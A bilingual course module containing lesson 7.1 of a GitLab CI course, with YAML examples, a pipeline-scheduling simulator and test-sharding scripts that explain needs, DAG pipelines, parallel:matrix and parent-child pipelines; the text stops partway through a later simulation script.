/**
 * jenkins-gitlab-ci — Chapter 7 — GitLab CI in depth / Chương 7 — GitLab CI đi sâu
 * Soạn: Gemini Neon (agy gemini-4-neon-high) theo scratchpad agy-a-jenkins-gitlab-ci/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200, link bài có thật, chống trùng DA-CO.md)
 * · soát kiến thức Gemini Carbon (agy gemini-4-carbon-high). Ghép bằng ghep.mjs 2026-12-08T18:34. GIỮ slug + title chương (seeder neo bằng chúng).
 */
import { SL } from './_slides.mjs';
export default {
  title: "Chapter 7 — GitLab CI in depth|||Chương 7 — GitLab CI đi sâu",
  description: "DAG, cache, tái sử dụng và biến.",
  lessons: [
    {
      title: "7.1 — needs and DAG pipelines, parallel and matrix|||7.1 — needs và pipeline dạng DAG, parallel và matrix",
      slug: "jgc-7-1-needs-dag",
      type: "LESSON",
      isFreePreview: true,
      description: "Bỏ chờ cả stage bằng needs mà không làm mất hàng rào trước deploy, dùng parallel:matrix, pipeline cha–con và đa dự án, và đọc đồ thị pipeline GitLab.",
      content: `${SL('jgc-07-1')}
<div class="ml-en">
<span class="eyebrow">Chapter 7 · Lesson 7.1 · needs, DAG, matrix, child pipelines</span>
<h2>needs removes the waiting, and also removes the fence that stages used to build for you</h2>
<p class="lead">This lesson answers: how can a GitLab job start as soon as what it needs is ready, instead of waiting for the whole previous stage. Afterwards you can write <code>needs</code>, <code>parallel:matrix</code>, parent-child and multi-project pipelines, and read the pipeline graph to find what is slow or dangerous.</p>

<p>A first-week internship task: your mentor says "the pipeline takes too long, the API build is ready early but keeps waiting for the web tests, can you shorten it?". It sounds small. Done well, the team waits less on every push. Done carelessly, an untested build goes straight to the test environment.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-2-2-needs">GitHub Actions 2.2 — needs</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-2-5-ma-tran">2.5 — matrix</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-7-1-duong-toi-han">7.1 — the critical path</a>: <code>needs</code> says which job waits for which, a matrix multiplies one job into many combinations, and the longest dependency chain decides the total time. The big difference here is direction: GitHub Actions runs in parallel by default and you <em>add</em> waiting with <code>needs</code>. GitLab waits stage by stage by default and you <em>remove</em> waiting with <code>needs</code>.</p></div>

<p>You need: the <code>jgc-lab</code> folder with <code>js-yaml</code> installed, the <code>labflow</code> project and a runner tagged <code>jgc-lab</code> (built in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>), and Node 22 or newer. Writing a single job was covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">lesson 6.2</a>.</p>

<h3>Analogy: a kitchen run by shifts and a kitchen run by dish</h3>
<p>A strict shift kitchen: <em>every</em> dish must be prepped before <em>any</em> dish goes on the stove. A salad that takes one minute still waits for the bone broth. A dish-by-dish kitchen is different: whichever dish has its ingredients ready moves on.</p>
<p><code>stages</code> are the shifts. <code>needs</code> is the sentence "when dish A is done, start B right away, do not wait for the shift to end". The drawing of who waits for whom is a <strong>DAG</strong> (directed acyclic graph): arrows go one way and never loop back. If A waits for B and B waits for A, neither can start.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Stages only</span><span class="lz-t">kiem → build → thu → deploy</span><span class="lz-d">The gate between two stages stays shut until the SLOWEST job of the previous one ends.</span></div>
<div class="lz-step"><span class="lz-k">With needs</span><span class="lz-t">each job has its own gate</span><span class="lz-d">build-api only looks at lint and test-api. It does not care that test-web is still running.</span></div>
<div class="lz-step"><span class="lz-k">What you gain</span><span class="lz-t">less idle waiting</span><span class="lz-d">The person who pushed learns earlier whether the API builds.</span></div>
<div class="lz-step"><span class="lz-k">What you lose</span><span class="lz-t">no default fence</span><span class="lz-d">A job waits only for what you name. Forget a name and that check no longer protects it.</span></div>
</div>

<h3>The LabFlow graph used in this lesson</h3>
<p>Assume LabFlow (lab room booking and equipment loans) has two parts: an API and a web app. <code>echo</code> stands in for real work, because we are studying <em>order</em>; only <code>test-api</code> and <code>smoke-api</code> call the two scripts already in <code>labflow/ci/</code> from lesson 0.1. (Job and stage names are Vietnamese: <code>kiem</code> = check, <code>thu</code> = try out.) Create <code>jgc-lab/b71</code> and save <code>dag.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">stages: [kiem, build, thu, deploy]

default:
  image: node:22
  tags: [jgc-lab]

lint:       { stage: kiem,  script: [echo lint] }
test-api:   { stage: kiem,  script: [./ci/test.sh] }
test-web:   { stage: kiem,  script: [echo test web] }

build-api:  { stage: build, script: [echo build api], needs: [lint, test-api] }
build-web:  { stage: build, script: [echo build web], needs: [lint, test-web] }

smoke-api:  { stage: thu,   script: [./ci/smoke.sh], needs: [build-api] }
e2e-web:    { stage: thu,   script: [echo e2e web],  needs: [build-api, build-web] }

deploy-thu: { stage: deploy, script: [echo deploy], needs: [smoke-api, e2e-web] }</code></pre>
<p>Writing <code>{ stage: …, script: […] }</code> on one line is still ordinary YAML (the config file format), just shorter. <code>default</code> gives every job the <code>node:22</code> image and the tag (runner selection label) <code>jgc-lab</code>.</p>
<div class="callout warn"><p><strong>To run the other files of this lesson on the lab:</strong> add <code>default: { tags: [jgc-lab] }</code> to <em>every</em> configuration file, including child files (<code>api/ci.yml</code>, <code>web/ci.yml</code>) and generated files (the generator must write that block too). Many example files below set no tag, while the runner from lesson 0.1 does not take untagged jobs and shared runners are turned off, so the jobs would stay <em>pending</em>. Trigger jobs need no runner. If you call another project, that project also needs a runner that can take its jobs.</p></div>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">lint · test-api · test-web</div><div class="lz-nsub">No needs, first stage: they start at once.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">build-api ← lint, test-api</div><div class="lz-nsub">build-web ← lint, test-web. Two separate lanes.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">smoke-api ← build-api</div><div class="lz-nsub">e2e-web ← build-api, build-web (both, because the web calls the API).</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">deploy-thu ← smoke-api, e2e-web</div><div class="lz-nsub">Deploy (to the test environment) only when both checks are green.</div></div></div>
</div>
<p>A <em>smoke test</em> calls a few addresses to see whether the app is alive. <em>e2e</em> (end-to-end) exercises a whole user flow.</p>

<h3>The rules of needs you will use</h3>
<table>
<thead><tr><th>You write</th><th>Meaning</th></tr></thead>
<tbody>
<tr><td><code>needs: [a, b]</code></td><td>Start as soon as a and b finish, even if other jobs of earlier stages are still running.</td></tr>
<tr><td><code>needs: []</code></td><td>Wait for nobody: start as soon as the pipeline is created.</td></tr>
<tr><td>No <code>needs</code></td><td>Stage order as usual: wait for all earlier stages.</td></tr>
<tr><td><code>needs</code> a job of the same stage</td><td>Allowed. The two jobs then run one after the other.</td></tr>
<tr><td>Size limit</td><td>At most 50 jobs in one <code>needs</code> list on GitLab.com; self-managed defaults to 50 and an administrator can change it.</td></tr>
<tr><td>Artifacts</td><td>A job with <code>needs</code> downloads artifacts (result files an earlier job left) only from the jobs it names. <code>artifacts: false</code> means wait but do not download. Artifacts are <strong>not passed along the chain</strong>: <code>deploy-thu</code> with <code>needs: [smoke-api, e2e-web]</code> does not receive the artifacts of <code>build-api</code>, even though both of those jobs need <code>build-api</code>. To get the build files, also name <code>build-api</code> in the <code>needs</code> of <code>deploy-thu</code>.</td></tr>
</tbody>
</table>
<p>By default, a job that needs a failed job does not run. Artifacts versus cache (a store of downloads reused between runs) belongs to <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">lesson 7.2</a>.</p>

<h3>What if the needed job is not there?</h3>
<p>A job with <code>rules</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">lesson 6.4</a>) may be absent from a pipeline. Say <code>build-web</code> exists only when <code>web/</code> changes. If another job still says <code>needs: [build-web]</code>, GitLab cannot create the pipeline. The docs show a message of the form <code>'unit_tests' job needs 'compile' job, but 'compile' does not exist in the pipeline</code>. Two fixes: give both jobs the same rule, or declare <code>optional: true</code> (wait if present, ignore if not). Use the second fix only for a job that is allowed to be absent. <strong>Do not use <code>optional: true</code> for a check that is mandatory before deploy</strong>: when <code>rules</code> leave the check out, the deploy still runs and no error is reported.</p>
<pre><code class="language-yaml">stages: [kiem, build, thu]

lint:
  stage: kiem
  script: [echo lint]

build-web:
  stage: build
  script: [echo build web]
  rules:
    - changes: [web/**/*]

quet-nhanh:
  stage: thu
  needs: []
  script: [echo quet]

smoke:
  stage: thu
  needs:
    - job: lint
      artifacts: false
    - job: build-web
      optional: true
  script: [echo smoke]</code></pre>
<p>(This file was only re-read with js-yaml, not run on GitLab.) <code>quet-nhanh</code> (quick scan) runs from the first second. <code>smoke</code> waits for <code>lint</code> without downloading anything from it, and waits for <code>build-web</code> if that job exists.</p>

<h3>Try it step by step 1: time both styles</h3>
<p>The authoring machine has no GitLab, so this is a <strong>simulation</strong>: a program reads the YAML above and schedules it. Job durations are assumed numbers in <code>phut.json</code> (minutes):</p>
<pre><code class="language-json">{
  "lint": 1, "test-api": 2, "test-web": 7,
  "build-api": 6, "build-web": 3,
  "smoke-api": 2, "e2e-web": 4,
  "deploy-thu": 1
}</code></pre>
<p>Save the simulator <code>mo-phong.mjs</code>:</p>
<pre><code class="language-javascript">// A tiny simulator for stages + needs. NOT GitLab, no real runner.
import fs from 'node:fs';
import yaml from 'js-yaml';

export const DONG_DAU = 'MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs)';
const KHOA_CHUNG = ['stages', 'default', 'variables', 'workflow', 'include'];

export function doc(tep) {
  const y = yaml.load(fs.readFileSync(new URL(tep, import.meta.url), 'utf8'));
  const jobs = Object.entries(y).filter(([ten]) =&gt; !KHOA_CHUNG.includes(ten) &amp;&amp; !ten.startsWith('.'));
  return { stages: y.stages, jobs: Object.fromEntries(jobs) };
}

// Whom does a job wait for? With needs: exactly the named jobs. Without: all jobs of earlier stages.
export function phaiCho({ stages, jobs }, ten, dungNeeds) {
  const job = jobs[ten];
  if (dungNeeds &amp;&amp; job.needs) return job.needs.map((n) =&gt; (typeof n === 'string' ? n : n.job));
  const bac = stages.indexOf(job.stage);
  return Object.keys(jobs).filter((t) =&gt; stages.indexOf(jobs[t].stage) &lt; bac);
}

export function lich(ci, phut, { dungNeeds = true, cho = Infinity, hong = [] } = {}) {
  const kq = {};
  const chuaXet = new Set(Object.keys(ci.jobs));
  let dangChay = [];
  let gio = 0;
  while (chuaXet.size || dangChay.length) {
    for (const ten of [...chuaXet]) {
      const truoc = phaiCho(ci, ten, dungNeeds);
      if (truoc.some((t) =&gt; !ci.jobs[t])) throw new Error(&#96;&#36;{ten} cần một job không có trong pipeline&#96;);
      if (!truoc.every((t) =&gt; kq[t]?.xong !== undefined)) continue;
      if (truoc.some((t) =&gt; kq[t].trangThai !== 'xanh')) {
        kq[ten] = { xong: gio, trangThai: 'bỏ qua' };
        chuaXet.delete(ten);
      } else if (dangChay.length &lt; cho) {
        kq[ten] = { batDau: gio, trangThai: 'đang chạy' };
        dangChay.push({ ten, het: gio + phut[ten] });
        chuaXet.delete(ten);
      }
    }
    if (!dangChay.length) {
      if (chuaXet.size &amp;&amp; [...chuaXet].every((t) =&gt; phaiCho(ci, t, dungNeeds).some((n) =&gt; chuaXet.has(n)))) {
        throw new Error('các job chờ nhau thành vòng');
      }
      continue;
    }
    gio = Math.min(...dangChay.map((d) =&gt; d.het));
    for (const d of dangChay.filter((d) =&gt; d.het === gio)) {
      Object.assign(kq[d.ten], { xong: gio, trangThai: hong.includes(d.ten) ? 'ĐỎ' : 'xanh' });
    }
    dangChay = dangChay.filter((d) =&gt; d.het !== gio);
  }
  return kq;
}

export const tong = (kq) =&gt; Math.max(...Object.values(kq).map((v) =&gt; v.xong));</code></pre>
<p>And the program <code>01-lich.mjs</code>:</p>
<pre><code class="language-javascript">// SIMULATION: one file, stages only vs with needs. Run: node 01-lich.mjs
import fs from 'node:fs';
import { DONG_DAU, doc, lich, tong, phaiCho } from './mo-phong.mjs';

const ci = doc('./dag.gitlab-ci.yml');
const phut = JSON.parse(fs.readFileSync(new URL('./phut.json', import.meta.url), 'utf8'));

console.log(DONG_DAU);
console.log('Thời lượng từng job là GIẢ ĐỊNH (phut.json), đơn vị phút.&#92;n');

const cu = lich(ci, phut, { dungNeeds: false });
const moi = lich(ci, phut);
const khung = (v) =&gt; &#96;&#36;{String(v.batDau).padStart(2)} → &#36;{String(v.xong).padStart(2)}&#96;;
console.log('job          chỉ stages   có needs');
for (const t of Object.keys(ci.jobs)) console.log(&#96;&#36;{t.padEnd(12)} &#36;{khung(cu[t])}      &#36;{khung(moi[t])}&#96;);
console.log(&#96;tổng         &#36;{tong(cu)} phút      &#36;{tong(moi)} phút&#96;);

// Critical path: walk back from the job that ends last, always taking the parent that ends last.
let t = Object.keys(moi).sort((a, b) =&gt; moi[b].xong - moi[a].xong)[0];
const duong = [t];
while (phaiCho(ci, t, true).length) {
  t = phaiCho(ci, t, true).sort((a, b) =&gt; moi[b].xong - moi[a].xong)[0];
  duong.unshift(t);
}
console.log(&#96;&#92;nđường tới hạn: &#36;{duong.map((d) =&gt; &#96;&#36;{d}(&#36;{phut[d]})&#96;).join(' → ')}&#96;);

console.log('&#92;nsố chỗ chạy cùng lúc   chỉ stages   có needs');
for (const cho of [1, 2, 3, Infinity]) {
  const a = tong(lich(ci, phut, { dungNeeds: false, cho }));
  const b = tong(lich(ci, phut, { cho }));
  console.log(&#96;&#36;{String(cho === Infinity ? 'không giới hạn' : cho).padEnd(22)} &#36;{String(a).padEnd(12)} &#36;{b}&#96;);
}</code></pre>
<p>Inside <code>jgc-lab/b71</code> run <code>node 01-lich.mjs</code>. Output on the authoring machine (macOS arm64, Node 26.8.1); the programs print Vietnamese: "chỉ stages" = stages only, "có needs" = with needs, "tổng" = total, "đường tới hạn" = critical path, "số chỗ chạy cùng lúc" = number of simultaneous slots, "không giới hạn" = unlimited:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs)
Thời lượng từng job là GIẢ ĐỊNH (phut.json), đơn vị phút.

job          chỉ stages   có needs
lint          0 →  1       0 →  1
test-api      0 →  2       0 →  2
test-web      0 →  7       0 →  7
build-api     7 → 13       2 →  8
build-web     7 → 10       7 → 10
smoke-api    13 → 15       8 → 10
e2e-web      13 → 17      10 → 14
deploy-thu   17 → 18      14 → 15
tổng         18 phút      15 phút

đường tới hạn: test-web(7) → build-web(3) → e2e-web(4) → deploy-thu(1)

số chỗ chạy cùng lúc   chỉ stages   có needs
1                      26           26
2                      19           16
3                      18           15
không giới hạn         18           15</div>
<p>Read three blocks.</p>
<ul>
<li><strong>First table.</strong> <code>build-api</code> starts at minute 2 instead of 7. The whole pipeline drops from 18 to 15 minutes <em>with these assumed numbers</em>.</li>
<li><strong>Critical path</strong> (the longest dependency chain): test-web → build-web → e2e-web → deploy-thu, adding up to exactly 15. To go faster you must shorten a link on this chain, most likely <code>test-web</code>. Optimising <code>test-api</code> would not cut a single minute from the total.</li>
<li><strong>Last table.</strong> With one slot both styles take 26 minutes. A DAG does not create machines. It helps only when a machine is idle and a job is blocked by a stage gate.</li>
</ul>
<p>The simulation ignores: waiting for a runner to pick the job, pulling images, fetching code, <code>allow_failure</code>, <code>rules</code>, manual jobs, and how real GitLab picks a job when slots are full (here: file order).</p>

<h3>Try it step by step 2: one missing name and the broken build ships</h3>
<p>This is the most important part of the lesson. Someone sees <code>deploy-thu</code> waiting a long time for <code>e2e-web</code> and deletes that name from <code>needs</code> to "speed up". <code>02-hong.mjs</code> makes <code>e2e-web</code> fail and shows what happens:</p>
<pre><code class="language-javascript">// SIMULATION: e2e-web fails, does the deploy job still run? Run: node 02-hong.mjs
import fs from 'node:fs';
import { DONG_DAU, doc, lich } from './mo-phong.mjs';

const phut = JSON.parse(fs.readFileSync(new URL('./phut.json', import.meta.url), 'utf8'));
console.log(DONG_DAU);

function thu(tieuDe, sua, tuyChon) {
  const ci = doc('./dag.gitlab-ci.yml');
  sua(ci.jobs);
  const kq = lich(ci, phut, { hong: ['e2e-web'], ...tuyChon });
  const d = kq['deploy-thu'];
  const cau = d.trangThai === 'bỏ qua' ? 'KHÔNG chạy' : &#96;ĐÃ chạy, phút &#36;{d.batDau} → &#36;{d.xong}&#96;;
  console.log(&#96;&#92;n== &#36;{tieuDe}&#96;);
  console.log(&#96;e2e-web: &#36;{kq['e2e-web'].trangThai} ở phút &#36;{kq['e2e-web'].xong}&#96;);
  console.log(&#96;deploy-thu: &#36;{cau}&#96;);
}

thu('A. chỉ stages', () =&gt; {}, { dungNeeds: false });
thu('B. needs đủ: [smoke-api, e2e-web]', () =&gt; {});
thu('C. "tối ưu" vội: needs chỉ còn [smoke-api]', (j) =&gt; { j['deploy-thu'].needs = ['smoke-api']; });</code></pre>
<p>Run <code>node 02-hong.mjs</code>:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs)

== A. chỉ stages
e2e-web: ĐỎ ở phút 17
deploy-thu: KHÔNG chạy

== B. needs đủ: [smoke-api, e2e-web]
e2e-web: ĐỎ ở phút 14
deploy-thu: KHÔNG chạy

== C. "tối ưu" vội: needs chỉ còn [smoke-api]
e2e-web: ĐỎ ở phút 14
deploy-thu: ĐÃ chạy, phút 10 → 11</div>
<p>("ĐỎ" = red/failed, "KHÔNG chạy" = did not run, "ĐÃ chạy" = ran.) Case C: the deploy finished at minute 11, while the test turned red at minute 14. The pipeline still ends red, but red <em>after the deploy happened</em>. With stages, the gate between stages stopped this for you. With needs, the fence is the list you write yourself.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "deploy only needs the build, why add the tests and slow it down".</strong> A job with <code>needs</code> does not look at jobs it does not name, even if they are red in an earlier stage. Avoid it: the deploy job must have an arrow path (direct or through intermediate jobs) from <em>every</em> mandatory check. When reviewing a change to <code>needs</code>, ask: "if this name goes, which check stops mattering?".</p><p>An arrow path still does not guarantee protection. The deploy runs anyway if: (1) a check has <code>allow_failure: true</code> and fails; (2) an intermediate job sets <code>when: always</code>, so it runs and turns green although the check before it failed; (3) a check is needed with <code>optional: true</code> and <code>rules</code> leave it out of the pipeline. So inspect the whole path for these three, and do not use <code>optional: true</code> for a check that is mandatory before deploy.</p></div>
<p>cuongthai.com has a related lesson: on 18/08/2026 the backend image built green, pushed green, swapped green, then the backend restarted in a loop and the API returned 502 for about seven minutes. "The build is green" is not "the image runs". So the arrow into a deploy should pass through a check that <em>runs</em> the thing, not only through the build.</p>

<h3>parallel: one job, several copies</h3>
<p><code>parallel: 3</code> makes GitLab create three jobs named <code>job-name 1/3</code>, <code>2/3</code>, <code>3/3</code> (values from 1 to 200). Each gets two variables: <code>CI_NODE_INDEX</code> (which copy am I) and <code>CI_NODE_TOTAL</code> (how many copies). GitLab does <em>not</em> split the work for you. The three copies run the same <code>script</code>.</p>
<p>Splitting tests is called <strong>sharding</strong>. Node has the flag <code>--test-shard=i/n</code> built in. In the job you write <code>node --test --test-shard=$CI_NODE_INDEX/$CI_NODE_TOTAL</code>. You can really run this part: create <code>chia/test</code> inside <code>b71</code> with a few <code>*.test.mjs</code> files (the authoring machine used 5 files with 9 empty cases in total: <code>dat-phong</code> 2, <code>thiet-bi</code> 3, <code>iot</code> 1, <code>tro-ly</code> 2, <code>dang-nhap</code> 1). A sample file, <code>chia/test/thiet-bi.test.mjs</code>:</p>
<pre><code class="language-javascript">import { test } from 'node:test';
test('thiet-bi: ca 1', () =&gt; {});
test('thiet-bi: ca 2', () =&gt; {});
test('thiet-bi: ca 3', () =&gt; {});</code></pre>
<p>Then run <code>04-chia-test.mjs</code>:</p>
<pre><code class="language-javascript">// REAL node --test --test-shard. This program sets CI_NODE_INDEX/CI_NODE_TOTAL
// in place of GitLab (with parallel: 3 GitLab sets them). Run: node 04-chia-test.mjs
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';

const thuMuc = new URL('./chia/', import.meta.url);
const tep = fs.readdirSync(new URL('test/', thuMuc)).sort().map((t) =&gt; &#96;test/&#36;{t}&#96;);
const chay = (them) =&gt; {
  const ra = execFileSync(process.execPath, ['--test', '--test-reporter=spec', ...them, ...tep],
    { cwd: thuMuc, encoding: 'utf8' });
  return ra.split('&#92;n').filter((d) =&gt; d.startsWith('✔')).map((d) =&gt; d.replace(/^✔ (.*) &#92;(.*&#92;)$/, '$1'));
};

console.log(&#96;cả bộ: &#36;{tep.length} tệp, &#36;{chay([]).length} ca test&#96;);

console.log('&#92;nparallel: 3 mà QUÊN chia — ba job cùng chạy một lệnh:');
let cong = 0;
for (let i = 1; i &lt;= 3; i++) cong += chay([]).length;
console.log(&#96;  tổng số ca đã chạy: &#36;{cong}&#96;);

console.log('&#92;nparallel: 3 và dùng --test-shard=$CI_NODE_INDEX/$CI_NODE_TOTAL:');
const tatCa = [];
for (let i = 1; i &lt;= 3; i++) {
  const env = { CI_NODE_INDEX: String(i), CI_NODE_TOTAL: '3' };
  const ds = chay([&#96;--test-shard=&#36;{env.CI_NODE_INDEX}/&#36;{env.CI_NODE_TOTAL}&#96;]);
  tatCa.push(...ds);
  const nhom = [...new Set(ds.map((d) =&gt; d.split(':')[0]))];
  console.log(&#96;  job &#36;{i}/3: &#36;{ds.length} ca — &#36;{nhom.join(', ')}&#96;);
}
console.log(&#96;  gộp lại: &#36;{tatCa.length} ca, trùng nhau: &#36;{tatCa.length - new Set(tatCa).size}&#96;);</code></pre>
<div class="out">cả bộ: 5 tệp, 9 ca test

parallel: 3 mà QUÊN chia — ba job cùng chạy một lệnh:
  tổng số ca đã chạy: 27

parallel: 3 và dùng --test-shard=$CI_NODE_INDEX/$CI_NODE_TOTAL:
  job 1/3: 4 ca — dang-nhap, thiet-bi
  job 2/3: 4 ca — dat-phong, tro-ly
  job 3/3: 1 ca — iot
  gộp lại: 9 ca, trùng nhau: 0</div>
<p>Forget the shard flag and you pay for three machines without getting faster: 27 test runs for 9 cases. Split properly and you get all 9 with no duplicates. Note that job 3 has only one case: Node splits by <em>file</em>, not by duration, so the parts can be uneven.</p>
<div class="callout warn"><p>Tests that share a database or a port may pass one after another and fail when run side by side. Each copy needs its own data. Service containers (a throwaway database next to the job) are covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">lesson 7.5</a>.</p></div>

<h3>parallel:matrix: multiply by axes, and link one to one</h3>
<p><code>parallel:matrix</code> gives each copy a different set of variables. Think of a uniform order form "size × colour": each cell is one shirt. Matrix variables become environment variables of the job, and can be used in <code>image</code> and <code>tags</code>. The generated job names look like <code>build-dich-vu: [api, 22]</code>. At most 200 combinations.</p>
<pre><code class="language-yaml">stages: [build, thu]

build-dich-vu:
  stage: build
  image: node:$NODE_VERSION
  parallel:
    matrix:
      - DICH_VU: [api, web, thu-iot]
        NODE_VERSION: ["22", "24"]
  script:
    - echo "build $DICH_VU tren Node $NODE_VERSION"

thu-dich-vu:
  stage: thu
  image: node:$NODE_VERSION
  parallel:
    matrix:
      - DICH_VU: [api, web, thu-iot]
        NODE_VERSION: ["22", "24"]
  needs:
    - job: build-dich-vu
      parallel:
        matrix:
          - DICH_VU: ['$[[ matrix.DICH_VU ]]']
            NODE_VERSION: ['$[[ matrix.NODE_VERSION ]]']
  script:
    - echo "thu $DICH_VU tren Node $NODE_VERSION"</code></pre>
<p>(This file has only been read with js-yaml and simulated below, not run on GitLab. To try it for real, put it on a trial branch and add your runner tag.)</p>
<p>Look at the <code>needs</code> block of <code>thu-dich-vu</code>. <code>$[[ matrix.DICH_VU ]]</code> is a <strong>matrix expression</strong> (available from GitLab 18.6): "take the value of the cell being built". Thanks to it, the <code>api</code> test waits only for the <code>api</code> build. Two conditions: inside <code>needs:parallel:matrix</code> the order of variable names must match the needed job; and the expression is substituted when the config is read, so it cannot refer to ordinary CI/CD variables.</p>
<pre><code class="language-javascript">// SIMULATION: which jobs parallel:matrix creates, and whom each waits for. Run: node 03-matrix.mjs
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (parallel:matrix, needs)');
const y = yaml.load(fs.readFileSync(new URL('./matrix.gitlab-ci.yml', import.meta.url), 'utf8'));

// Each matrix entry: multiply all values. Several entries: concatenate the results.
const no = (matrix) =&gt; matrix.flatMap((muc) =&gt; Object.entries(muc).reduce(
  (ds, [khoa, gt]) =&gt; ds.flatMap((o) =&gt; [gt].flat().map((v) =&gt; ({ ...o, [khoa]: v }))), [{}]));
const ten = (job, o) =&gt; &#96;&#36;{job}: [&#36;{Object.values(o).join(', ')}]&#96;;

const cha = no(y['build-dich-vu'].parallel.matrix);
const con = no(y['thu-dich-vu'].parallel.matrix);
console.log(&#96;build-dich-vu nở thành &#36;{cha.length} job, thu-dich-vu nở thành &#36;{con.length} job&#92;n&#96;);

console.log('A. needs theo biểu thức matrix (1 chờ đúng 1):');
for (const o of con) console.log(&#96;  &#36;{ten('thu-dich-vu', o)}  chờ  &#36;{ten('build-dich-vu', o)}&#96;);

console.log('&#92;nB. nếu viết needs: [build-dich-vu] (chỉ tên gốc):');
console.log(&#96;  mỗi job thu chờ cả &#36;{cha.length} job build → &#36;{cha.length * con.length} mũi tên thay vì &#36;{con.length}&#96;);

const them = [{ DICH_VU: ['api', 'web', 'thu-iot'], NODE_VERSION: ['22', '24'], MUI_GIO: ['UTC', 'Asia/Tokyo', 'Europe/Berlin'] }];
console.log(&#96;&#92;nC. thêm trục MUI_GIO 3 giá trị: &#36;{no(them).length} job cho MỖI tên job (giới hạn 200)&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (parallel:matrix, needs)
build-dich-vu nở thành 6 job, thu-dich-vu nở thành 6 job

A. needs theo biểu thức matrix (1 chờ đúng 1):
  thu-dich-vu: [api, 22]  chờ  build-dich-vu: [api, 22]
  thu-dich-vu: [api, 24]  chờ  build-dich-vu: [api, 24]
  thu-dich-vu: [web, 22]  chờ  build-dich-vu: [web, 22]
  thu-dich-vu: [web, 24]  chờ  build-dich-vu: [web, 24]
  thu-dich-vu: [thu-iot, 22]  chờ  build-dich-vu: [thu-iot, 22]
  thu-dich-vu: [thu-iot, 24]  chờ  build-dich-vu: [thu-iot, 24]

B. nếu viết needs: [build-dich-vu] (chỉ tên gốc):
  mỗi job thu chờ cả 6 job build → 36 mũi tên thay vì 6

C. thêm trục MUI_GIO 3 giá trị: 18 job cho MỖI tên job (giới hạn 200)</div>
<p>Block B is a common trap: <code>needs</code> pointing at the <em>base name</em> of a parallel job means waiting for <strong>all</strong> copies. It is not wrong, but your DAG turns back into a stage gate: if <code>web</code> is slow, the <code>api</code> test waits too. (The "18 jobs" in block C means three time zones added as a third axis.)</p>
<p>Self-managed GitLab older than 18.6 does not understand the expression. Then write concrete values in <code>needs:parallel:matrix</code> (<code>DICH_VU: [api]</code>) for each job: longer but clear. Also, <code>optional: true</code> cannot be combined with <code>needs:parallel:matrix</code>.</p>
<p>Do not add axes for show. Block C shows that three time zones give 18 jobs per job name. Every job costs a slot and an image pull. Jenkins matrices were covered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-3-song-song">lesson 2.3</a>.</p>

<h3>Parent-child pipelines: split one big file into several pipelines</h3>
<p>In a monorepo (one repository holding several parts), a single CI file grows fast. A <strong>parent-child pipeline</strong>: a special job uses the <code>trigger</code> keyword to create another pipeline <em>in the same project</em>, reading its config from another file. Think of a foreman who does not do the work but hands each team its own work order.</p>
<pre><code class="language-yaml">stages: [kich-hoat, deploy]

api:
  stage: kich-hoat
  trigger:
    include:
      - local: api/ci.yml
    strategy: mirror
  rules:
    - changes: [api/**/*]

web:
  stage: kich-hoat
  trigger:
    include:
      - local: web/ci.yml
    strategy: mirror
  rules:
    - changes: [web/**/*]

deploy-thu:
  stage: deploy
  script:
    - echo "deploy thu"</code></pre>
<p>(Not run on GitLab: only read with js-yaml. <code>api/ci.yml</code> and <code>web/ci.yml</code> are CI files you would place in those two folders.)</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">parent pipeline</span><span class="lz-v">Jobs api and web (trigger jobs). They use no runner and have no script.</span></div>
<div class="lz-layer"><span class="lz-k">child pipeline api</span><span class="lz-v">Reads api/ci.yml. Has its own stages, jobs, needs.</span></div>
<div class="lz-layer"><span class="lz-k">child pipeline web</span><span class="lz-v">Reads web/ci.yml. Red or green independently of the other child.</span></div>
<div class="lz-layer"><span class="lz-k">back to the parent</span><span class="lz-v">With strategy: mirror, the trigger job carries the child pipeline's exact status.</span></div>
</div>
<p><code>strategy</code> is the easiest thing to get wrong. Without it, the trigger job is marked successful as soon as the child pipeline is <em>created</em>. It does not wait for the child to finish. <code>strategy: mirror</code> (since GitLab 18.2) copies the status exactly. You will see <code>strategy: depend</code> in older files; the documentation now recommends <code>mirror</code>.</p>
<pre><code class="language-javascript">// SIMULATION: is the trigger job green or red, with and without strategy. Run: node 05-trigger.mjs
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (trigger:strategy)');
const y = yaml.load(fs.readFileSync(new URL('./cha.gitlab-ci.yml', import.meta.url), 'utf8'));
